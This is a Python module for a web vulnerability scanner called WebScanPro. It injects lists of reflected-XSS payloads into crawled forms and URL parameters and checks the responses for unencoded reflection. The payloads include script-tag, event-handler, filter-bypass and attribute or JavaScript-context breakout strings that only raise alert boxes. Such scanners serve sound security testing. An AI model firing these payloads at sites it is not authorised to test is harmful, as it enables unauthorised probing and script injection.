"""
WebScanPro - XSS Vulnerability Testing Module
Author: [Your Name]
Date: December 2025

This module tests for Cross-Site Scripting (XSS) vulnerabilities.

Features:
- Reflected XSS detection
- Context-aware payload testing (HTML, JavaScript, attributes)
- Tests both GET and POST parameters
- Multiple bypass techniques
- DOM-based XSS detection hints
"""

import requests
import re
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, urlunparse
from html import unescape
import time


class XSSScanner:
    """XSS vulnerability scanner."""
    
    # XSS payloads for different contexts
    BASIC_PAYLOADS = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert('XSS')>",
        "'\"><script>alert(String.fromCharCode(88,83,83))</script>",
        "<iframe src=javascript:alert('XSS')>",
        "<body onload=alert('XSS')>",
    ]
    
    # Payloads to bypass filters
    BYPASS_PAYLOADS = [
        "<ScRiPt>alert('XSS')</ScRiPt>",
        "<script>alert(String.fromCharCode(88,83,83))</script>",
        "<<script>alert('XSS')//<<\/script>",
        "<script>alert`XSS`</script>",
        "<img src=x onerror=alert`XSS`>",
        "javascript:alert('XSS')",
        "<svg/onload=alert('XSS')>",
        "<marquee onstart=alert('XSS')>",
        "<details open ontoggle=alert('XSS')>",
    ]
    
    # Context-specific payloads
    ATTRIBUTE_PAYLOADS = [
        "\" onmouseover=\"alert('XSS')\"",
        "' onmouseover='alert(\"XSS\")'",
        "\" autofocus onfocus=\"alert('XSS')\"",
        "' autofocus onfocus='alert(\"XSS\")'",
    ]
    
    JAVASCRIPT_CONTEXT_PAYLOADS = [
        "';alert('XSS');//",
        "\";alert('XSS');//",
        "</script><script>alert('XSS')</script>",
    ]
    
    def __init__(self, target_url, timeout=10, verbose=False):
        """
        Initialize the XSS scanner.
        
        Args:
            target_url (str): The target URL
            timeout (int): Request timeout in seconds
            verbose (bool): Enable verbose output
        """
        self.target_url = target_url.rstrip('/')
        self.domain = urlparse(target_url).netloc
        self.timeout = timeout
        self.verbose = verbose
        self.vulnerabilities = []
        
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'WebScanPro/1.0 XSS Scanner'
        })
    
    def log(self, message):
        """Print verbose log messages."""
        if self.verbose:
            print(message)
    
    def detect_xss_in_response(self, response_text, payload):
        """
        Check if payload is reflected in response without proper encoding.
        
        Args:
            response_text (str): HTTP response body
            payload (str): The XSS payload that was sent
            
        Returns:
            dict: Detection results with context information
        """
        # Decode HTML entities for comparison
        decoded_response = unescape(response_text)
        
        # Check for exact reflection
        if payload in decoded_response or payload in response_text:
            # Determine context
            context = self._determine_injection_context(response_text, payload)
            return {
                'detected': True,
                'context': context,
                'exact_match': True
            }
        
        # Check for partial reflection (might be filtered)
        payload_parts = re.split(r'[<>"\']', payload)
        dangerous_parts = [p for p in payload_parts if len(p) > 3]
        
        for part in dangerous_parts:
            if part in decoded_response:
                return {
                    'detected': True,
                    'context': 'partial',
                    'exact_match': False,
                    'reflected_part': part
                }
        
        return {'detected': False}
    
    def _determine_injection_context(self, response_text, payload):
        """
        Determine where in the HTML the payload was reflected.
        
        Args:
            response_text (str): HTTP response body
            payload (str): The reflected payload
            
        Returns:
            str: Context type (html_body, html_attribute, javascript, etc.)
        """
        # Find payload location in response
        try:
            index = response_text.index(payload)
            
            # Check surrounding context
            before = response_text[max(0, index-50):index]
            after = response_text[index+len(payload):index+len(payload)+50]
            
            # Check if in script tag
            if '<script' in before.lower() and '</script>' in after.lower():
                return 'javascript'
            
            # Check if in HTML attribute
            if '"' in before[-20:] or "'" in before[-20:]:
                return 'html_attribute'
            
            # Check if in HTML tag
            if '<' in before[-10:] and '>' in after[:10]:
                return 'html_tag'
            
            # Default to HTML body
            return 'html_body'
            
        except ValueError:
            return 'unknown'
    
    def test_url_parameter(self, url, param_name, param_value):
        """
        Test a URL parameter for XSS vulnerabilities.
        
        Args:
            url (str): Target URL
            param_name (str): Parameter name to test
            param_value (str): Original parameter value
            
        Returns:
            list: List of found vulnerabilities
        """
        found_vulns = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        # Combine all payloads
        all_payloads = (self.BASIC_PAYLOADS + self.BYPASS_PAYLOADS + 
                       self.ATTRIBUTE_PAYLOADS + self.JAVASCRIPT_CONTEXT_PAYLOADS)
        
        self.log(f"[*] Testing URL parameter: {param_name}")
        
        for payload in all_payloads:
            # Create modified parameters
            test_params = params.copy()
            test_params[param_name] = [payload]
            
            # Build test URL
            new_query = urlencode(test_params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, ''
            ))
            
            try:
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check for XSS
                detection = self.detect_xss_in_response(response.text, payload)
                
                if detection['detected']:
                    vuln = {
                        'type': 'Reflected XSS',
                        'url': url,
                        'method': 'GET',
                        'parameter': param_name,
                        'payload': payload,
                        'context': detection.get('context', 'unknown'),
                        'severity': 'High',
                        'exact_match': detection.get('exact_match', False)
                    }
                    found_vulns.append(vuln)
                    print(f"[!] XSS found: {param_name} in {url}")
                    print(f"    Payload: {payload}")
                    print(f"    Context: {detection.get('context')}")
                    break  # Stop testing this parameter after first finding
                
                time.sleep(0.3)  # Rate limiting
                
            except requests.exceptions.RequestException as e:
                self.log(f"[ERROR] Request failed: {str(e)}")
        
        return found_vulns
    
    def test_form_input(self, form_data):
        """
        Test a form input for XSS vulnerabilities.
        
        Args:
            form_data (dict): Form metadata from crawler
            
        Returns:
            list: List of found vulnerabilities
        """
        found_vulns = []
        form_url = form_data['url']
        form_action = form_data['action']
        form_method = form_data['method'].upper()
        
        self.log(f"[*] Testing form at: {form_url}")
        self.log(f"    Action: {form_action}, Method: {form_method}")
        
        # Test each input field
        for input_field in form_data['inputs']:
            input_name = input_field['name']
            input_type = input_field.get('type', 'text')
            
            # Skip certain input types
            if input_type in ['submit', 'button', 'hidden', 'file']:
                continue
            
            self.log(f"    Testing input: {input_name} ({input_type})")
            
            # Prepare form data
            form_payload = {}
            for inp in form_data['inputs']:
                if inp['name'] == input_name:
                    form_payload[inp['name']] = ''  # Will be replaced with payload
                else:
                    form_payload[inp['name']] = inp.get('value', 'test')
            
            # Test with payloads
            all_payloads = self.BASIC_PAYLOADS + self.BYPASS_PAYLOADS[:3]
            
            for payload in all_payloads:
                form_payload[input_name] = payload
                
                try:
                    if form_method == 'POST':
                        response = self.session.post(
                            form_action, 
                            data=form_payload, 
                            timeout=self.timeout
                        )
                    else:
                        response = self.session.get(
                            form_action, 
                            params=form_payload, 
                            timeout=self.timeout
                        )
                    
                    # Check for XSS
                    detection = self.detect_xss_in_response(response.text, payload)
                    
                    if detection['detected']:
                        vuln = {
                            'type': 'Reflected XSS',
                            'url': form_url,
                            'form_action': form_action,
                            'method': form_method,
                            'parameter': input_name,
                            'payload': payload,
                            'context': detection.get('context', 'unknown'),
                            'severity': 'High',
                            'exact_match': detection.get('exact_match', False)
                        }
                        found_vulns.append(vuln)
                        print(f"[!] XSS found: {input_name} in form at {form_url}")
                        print(f"    Payload: {payload}")
                        print(f"    Context: {detection.get('context')}")
                        break  # Stop testing this input after first finding
                    
                    time.sleep(0.3)  # Rate limiting
                    
                except requests.exceptions.RequestException as e:
                    self.log(f"[ERROR] Request failed: {str(e)}")
        
        return found_vulns
    
    def test_vulnerabilities(self, crawl_results=None):
        """
        Test for XSS vulnerabilities using crawler results.
        
        Args:
            crawl_results (dict): Results from web crawler (optional)
            
        Returns:
            dict: Scan results with found vulnerabilities
        """
        print("\n" + "=" * 60)
        print("XSS VULNERABILITY SCANNER")
        print("=" * 60)
        print(f"Target: {self.target_url}")
        print("-" * 60)
        
        # Test discovered forms
        if crawl_results and 'discovered_forms' in crawl_results:
            forms = crawl_results['discovered_forms']
            print(f"[*] Testing {len(forms)} forms for XSS...")
            
            for form in forms:
                vulns = self.test_form_input(form)
                self.vulnerabilities.extend(vulns)
        
        # Test URLs with parameters
        if crawl_results and 'discovered_links' in crawl_results:
            links_with_params = [
                link for link in crawl_results['discovered_links']
                if '?' in link
            ]
            
            print(f"[*] Testing {len(links_with_params)} URLs with parameters...")
            
            for link in links_with_params:
                parsed = urlparse(link)
                params = parse_qs(parsed.query)
                
                for param_name, param_values in params.items():
                    param_value = param_values[0] if param_values else ''
                    vulns = self.test_url_parameter(link, param_name, param_value)
                    self.vulnerabilities.extend(vulns)
        
        # Prepare results
        results = {
            'target': self.target_url,
            'scan_type': 'XSS Vulnerability Scan',
            'vulnerabilities_found': len(self.vulnerabilities),
            'vulnerabilities': self.vulnerabilities
        }
        
        print("-" * 60)
        print(f"[✓] XSS scan complete!")
        print(f"[✓] Vulnerabilities found: {len(self.vulnerabilities)}")
        print("=" * 60)
        
        return results


def main():
    """Example usage of the XSS Scanner."""
    import sys
    import json
    
    if len(sys.argv) < 2:
        print("Usage: python xss_scanner.py <target_url> [crawl_results.json]")
        print("Example: python xss_scanner.py http://testphp.vulnweb.com")
        sys.exit(1)
    
    target_url = sys.argv[1]
    
    # Load crawler results if provided
    crawl_results = None
    if len(sys.argv) > 2:
        try:
            with open(sys.argv[2], 'r') as f:
                crawl_results = json.load(f)
        except Exception as e:
            print(f"[ERROR] Failed to load crawler results: {e}")
    
    # Run XSS scanner
    scanner = XSSScanner(target_url, verbose=True)
    results = scanner.test_vulnerabilities(crawl_results)
    
    # Save results
    output_file = 'reports/xss_results.json'
    with open(output_file, 'w') as f:
        json.dump(results, f, indent=4)
    print(f"\n[✓] Results saved to {output_file}")


if __name__ == "__main__":
    main()
